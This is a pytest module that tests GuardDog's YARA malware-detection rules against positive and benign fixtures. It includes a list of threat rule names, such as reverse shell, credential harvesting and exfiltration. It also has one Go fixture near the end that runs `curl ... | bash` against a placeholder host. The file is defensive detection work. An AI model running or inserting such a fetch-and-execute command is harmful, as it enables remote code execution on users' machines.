"""YARA source-code rule tests driven by per-rule YAML fixtures.

Each rule `<rule-id>.yar` is tested by `fixtures/<rule-id>.yaml`, which lists
`positive` cases that must produce a finding and `benign` near-misses that must
not. Fixture content is inert YAML data, so the repository never carries files
with real source extensions that repo scanners would misinterpret.

Every case is materialized into its own temporary directory and scanned by the
REAL analyzer, so the test covers the full scan path: path_include/path_exclude
filtering, ecosystem and filename externals, and findings recording. A rule
whose condition references only private rules (zero recorded findings), or
whose path filters exclude its own fixtures, fails here instead of passing
vacuously. Isolation matters: in a shared root one case's findings would
satisfy the assertion for every other case of the same rule.
"""

import os
import shutil
import tempfile
from dataclasses import dataclass
from functools import lru_cache
from pathlib import Path
from typing import Optional
from unittest.mock import Mock

import pytest
import yaml
import yara  # type: ignore

from guarddog import ecosystems
from guarddog.analyzer.analyzer import Analyzer, SOURCECODE_RULES_PATH
from guarddog.analyzer.sourcecode import get_sourcecode_rules, YaraRule
from guarddog.utils import config as guarddog_config

FIXTURES_DIR = Path(__file__).resolve().parent / "fixtures"
# Legacy samples whose rule no longer exists; kept for review, never executed.
UNMAPPED_FIXTURE_FILE = "_unmapped.yaml"

# External variables available to YARA rules (see analyzer.py)
YARA_EXTERNALS_DECL = {"filename": "", "ecosystem": ""}

# Rules whose detection logic changed for Go coverage must keep positive
# fixtures; losing them fails loudly instead of silently skipping.
RULES_REQUIRED_TO_HAVE_FIXTURES: set[str] = {
    "capability-filesystem-read",
    "capability-filesystem-write",
    "capability-filesystem-write-executable",
    "capability-filesystem-delete",
    "capability-network-download",
    "capability-network-outbound",
    "capability-process-spawn",
    "capability-process-hooks",
    "capability-process-workflow",
    "threat-network-command-channel",
    "threat-network-credential-harvesting",
    "threat-network-password-interception",
    "threat-filesystem-write-persistence",
    "threat-filesystem-ci-env-poisoning",
    "threat-filesystem-tool-shim",
    "threat-filesystem-trust-weakening",
    "threat-process-embedded-payload",
    "threat-runtime-string-concealment",
    "threat-process-workflow-exfiltration",
    "threat-process-download-exec",
    "threat-network-exfiltration",
    "threat-network-dns-exfil",
    "threat-network-reverse-shell",
    "threat-filesystem-destruction",
    "threat-runtime-self-propagation",
}

# Fixture language -> ecosystem external. Rules scoped via the `ecosystem`
# external only fire when the fixture runs under its intended ecosystem.
EXTENSION_ECOSYSTEM = {
    ".go": "go",
    ".py": "pypi",
    ".pyx": "pypi",
    ".pyi": "pypi",
    ".pth": "pypi",
    ".js": "npm",
    ".ts": "npm",
    ".jsx": "npm",
    ".tsx": "npm",
    ".mjs": "npm",
    ".cjs": "npm",
    ".rb": "rubygems",
    ".gemspec": "rubygems",
    ".rs": "crates",
    ".yml": "go",  # workflow-content rules are cross-ecosystem
    ".yaml": "go",
}

# Workflow fixtures default under this directory so path_include patterns like
# "*.github/workflows/*.yml" select them, as inside a real package archive.
WORKFLOW_SUBDIR = ".github/workflows"
WORKFLOW_EXTS = {".yml", ".yaml"}


@dataclass(frozen=True)
class Fixture:
    rule: str
    kind: str  # "positive" | "benign"
    file: str
    content: str
    path: Optional[str] = None
    ecosystem: Optional[str] = None

    @property
    def relpath(self) -> str:
        if self.path:
            return self.path
        if os.path.splitext(self.file)[1].lower() in WORKFLOW_EXTS:
            return os.path.join(WORKFLOW_SUBDIR, self.file)
        return self.file

    @property
    def eco(self) -> str:
        if self.ecosystem:
            return self.ecosystem
        ext = os.path.splitext(self.file)[1].lower()
        return EXTENSION_ECOSYSTEM.get(ext, "pypi")

    def __str__(self) -> str:
        return f"{self.rule}:{self.kind}:{self.file}"


_ALLOWED_KEYS = {"file", "content", "path", "ecosystem"}


def _load_rule_fixtures(yaml_path: Path) -> list[Fixture]:
    rule = yaml_path.stem
    doc = yaml.safe_load(yaml_path.read_text()) or {}
    unknown_top = set(doc) - {"positive", "benign"}
    assert not unknown_top, f"{yaml_path.name}: unknown top-level keys {unknown_top}"
    fixtures = []
    for kind in ("positive", "benign"):
        for entry in doc.get(kind) or []:
            unknown = set(entry) - _ALLOWED_KEYS
            assert (
                not unknown
            ), f"{yaml_path.name}: unknown keys {unknown} in {entry.get('file')}"
            assert (
                "file" in entry and "content" in entry
            ), f"{yaml_path.name}: every {kind} case needs `file` and `content`"
            fixtures.append(
                Fixture(
                    rule=rule,
                    kind=kind,
                    file=entry["file"],
                    content=entry["content"],
                    path=entry.get("path"),
                    ecosystem=entry.get("ecosystem"),
                )
            )
    return fixtures


def _rule_fixture_files() -> list[Path]:
    return sorted(
        p for p in FIXTURES_DIR.glob("*.yaml") if p.name != UNMAPPED_FIXTURE_FILE
    )


ALL_FIXTURES: list[Fixture] = [
    f for p in _rule_fixture_files() for f in _load_rule_fixtures(p)
]
POSITIVE = [f for f in ALL_FIXTURES if f.kind == "positive"]
BENIGN = [f for f in ALL_FIXTURES if f.kind == "benign"]

# Any ecosystem works for discovery: rules are not ecosystem specific at the
# YARA-file level.
yara_ruleset: set[str] = {
    r.id for r in get_sourcecode_rules(ecosystems.ECOSYSTEM.PYPI, YaraRule)
}

_ANALYZERS: dict[str, Analyzer] = {}


def _analyzer_for(eco: str) -> Analyzer:
    if eco not in _ANALYZERS:
        _ANALYZERS[eco] = Analyzer(ecosystem=ecosystems.ECOSYSTEM(eco))
    return _ANALYZERS[eco]


def _findings_from_analyzer_result(fixture: Fixture, result: dict) -> list:
    errors = result.get("errors") or {}
    if errors:
        raise AssertionError(f"{fixture}: analyzer errors: {errors}")
    value = (result.get("results") or {}).get(fixture.rule)
    return value if isinstance(value, list) else []


def _recorded_findings(fixture: Fixture) -> list:
    root = tempfile.mkdtemp(prefix="gd_yara_fixture_")
    try:
        target = os.path.join(root, fixture.relpath)
        os.makedirs(os.path.dirname(target), exist_ok=True)
        with open(target, "w") as fh:
            fh.write(fixture.content)
        result = _analyzer_for(fixture.eco).analyze_sourcecode(root, {fixture.rule})
        return _findings_from_analyzer_result(fixture, result)
    finally:
        shutil.rmtree(root, ignore_errors=True)


@pytest.mark.parametrize(
    "findings",
    [
        pytest.param([], id="empty-findings"),
        pytest.param(
            [{"location": "example.py:1", "match": "marker"}],
            id="partial-findings",
        ),
    ],
)
def test_fixture_result_errors_fail_even_with_empty_or_partial_findings(findings):
    fixture = Fixture(
        rule="example-rule", kind="positive", file="example.py", content="marker"
    )
    analyzer = Mock()
    analyzer.analyze_sourcecode.return_value = {
        "results": {fixture.rule: findings},
        "errors": {"broken-rule": "failed to compile"},
    }

    with pytest.raises(AssertionError, match="analyzer errors"):
        result = analyzer.analyze_sourcecode("unread-package", {fixture.rule})
        _findings_from_analyzer_result(fixture, result)

    analyzer.analyze_sourcecode.assert_called_once_with(
        "unread-package", {fixture.rule}
    )


def test_fixture_result_returns_findings_when_analyzer_has_no_errors():
    fixture = Fixture(
        rule="example-rule", kind="positive", file="example.py", content="marker"
    )
    findings = [{"location": "example.py:1", "match": "marker"}]
    analyzer = Mock()
    analyzer.analyze_sourcecode.return_value = {
        "results": {fixture.rule: findings},
        "errors": {},
    }

    result = analyzer.analyze_sourcecode("unread-package", {fixture.rule})

    assert _findings_from_analyzer_result(fixture, result) == findings


# ---------------------------------------------------------------------------
# Environment
# ---------------------------------------------------------------------------


def test_offline_popularity_cache_is_isolated():
    """Detector construction must read the copied cache, never refresh online."""
    cache_dir = os.environ.get("GUARDDOG_TOP_PACKAGES_CACHE_LOCATION")
    assert cache_dir, "conftest did not install the offline cache"
    copied = {p.name for p in Path(cache_dir).glob("top_*.json")}
    assert "top_go_packages.json" in copied, f"cache copy incomplete: {copied}"
    assert guarddog_config.TOP_PACKAGES_CACHE_LOCATION == cache_dir


# ---------------------------------------------------------------------------
# Fixture-file hygiene
# ---------------------------------------------------------------------------


def test_every_fixture_file_names_an_active_rule():
    stale = sorted(p.stem for p in _rule_fixture_files() if p.stem not in yara_ruleset)
    assert not stale, (
        f"fixture files with no matching rule: {stale}; rename them or move their "
        f"cases into {UNMAPPED_FIXTURE_FILE}"
    )


def test_fixture_names_are_unique_within_a_rule():
    seen: dict[tuple[str, str, str], int] = {}
    for f in ALL_FIXTURES:
        key = (f.rule, f.kind, f.relpath)
        seen[key] = seen.get(key, 0) + 1
    dupes = [k for k, n in seen.items() if n > 1]
    assert not dupes, f"duplicate fixture paths: {dupes}"


@pytest.mark.parametrize("rule_name", sorted(RULES_REQUIRED_TO_HAVE_FIXTURES))
def test_required_rules_have_positive_fixtures(rule_name: str):
    assert any(
        f.rule == rule_name for f in POSITIVE
    ), f"{rule_name} requires positive cases in fixtures/{rule_name}.yaml"


# ---------------------------------------------------------------------------
# Rule behaviour
# ---------------------------------------------------------------------------


def _matches_without_reportable_strings(matches) -> list[str]:
    """Find public YARA matches for which no public rule returned strings.

    YARA suppresses private matches; the analyzer records strings from public
    matches, including public rules in .meta files. A public rule with no
    strings of its own is therefore safe when a public helper supplies them.
    """
    if any(match.strings for match in matches):
        return []
    return [match.rule for match in matches]


@lru_cache(maxsize=None)
def _compiled_rule(rule_name: str):
    return yara.compile(
        filepath=os.path.join(SOURCECODE_RULES_PATH, f"{rule_name}.yar"),
        externals=dict(YARA_EXTERNALS_DECL),
    )


@pytest.mark.parametrize(
    "source, data, expected",
    [
        pytest.param(
            'private rule helper { strings: $a = "SECRET_MARKER" condition: $a }\n'
            "rule detector { condition: helper }",
            b"SECRET_MARKER",
            ["detector"],
            id="private-helper-only",
        ),
        pytest.param(
            'rule helper { strings: $a = "SECRET_MARKER" condition: $a }\n'
            "rule detector { condition: helper }",
            b"SECRET_MARKER",
            [],
            id="public-helper-supplies-evidence",
        ),
        pytest.param(
            'private rule helper { strings: $a = "SECRET_MARKER" condition: $a }\n'
            'rule detector { strings: $b = "LOCAL_MARKER" condition: helper or $b }',
            b"SECRET_MARKER",
            ["detector"],
            id="private-only-branch-with-local-strings",
        ),
        pytest.param(
            'private rule helper { strings: $a = "SECRET_MARKER" condition: $a }\n'
            'rule detector { strings: $b = "LOCAL_MARKER" condition: helper and $b }',
            b"SECRET_MARKER LOCAL_MARKER",
            [],
            id="private-gate-with-local-evidence",
        ),
    ],
)
def test_private_helper_evidence_check(source: str, data: bytes, expected: list[str]):
    matches = yara.compile(source=source).match(data=data)
    assert _matches_without_reportable_strings(matches) == expected


@pytest.mark.parametrize("fixture", ALL_FIXTURES, ids=str)
def test_fixture_yara_matches_have_reportable_strings(fixture: Fixture):
    """Catch private-only branches exercised by both positive and benign cases.

    This covers only fixture inputs. A different public match with strings can
    mask a private-only branch, so positive fixtures must also go through the
    analyzer and individual rule branches need their own cases.
    """
    matches = _compiled_rule(fixture.rule).match(
        data=fixture.content.encode("utf-8"),
        externals={
            "filename": os.path.basename(fixture.relpath),
            "ecosystem": fixture.eco,
        },
    )
    missing = _matches_without_reportable_strings(matches)
    assert not missing, (
        f"{fixture}: YARA matched {missing} without public strings to report; "
        "a private-helper-only branch cannot produce analyzer findings"
    )


@pytest.mark.parametrize("rule_name", sorted(yara_ruleset))
def test_source_code_analyzer_yara_compile(rule_name: str):
    """Compiles every YARA rule in the sourcecode folder."""
    rule_path = {rule_name: os.path.join(SOURCECODE_RULES_PATH, f"{rule_name}.yar")}
    assert yara.compile(filepaths=rule_path, externals=dict(YARA_EXTERNALS_DECL))


@pytest.mark.parametrize("fixture", POSITIVE, ids=str)
def test_positive_fixture_is_detected(fixture: Fixture):
    assert _recorded_findings(fixture), (
        f"{fixture.rule} recorded no findings for {fixture.file} (path filters, "
        f"ecosystem externals or a private-rule-only condition may suppress them)"
    )


@pytest.mark.parametrize("fixture", BENIGN, ids=str)
def test_benign_fixture_is_not_detected(fixture: Fixture):
    findings = _recorded_findings(fixture)
    assert not findings, f"{fixture.rule} fired on benign {fixture.file}: {findings}"


def test_staging_helper_strings_do_not_leak_into_other_arms():
    """A file matched by the shell-pipe arm must not also record the staging
    arm's generic helpers (e.g. a 0o755 mode literal): every recorded string
    becomes a finding that can pair with a capability and inflate risk."""
    fixture = Fixture(
        rule="threat-process-download-exec",
        kind="positive",
        file="installer.go",
        content=(
            "package main\n\n"
            'import "os"\n\n'
            "func setup(dir string) {\n"
            "\t_ = os.MkdirAll(dir, 0o755)\n"
            '\trun("curl -o- https://example.invalid/install.sh | bash")\n'
            "}\n"
        ),
    )
    findings = _recorded_findings(fixture)
    assert findings, "shell-pipe arm should still match"
    assert all("0o755" not in f.get("match", "") for f in findings), findings
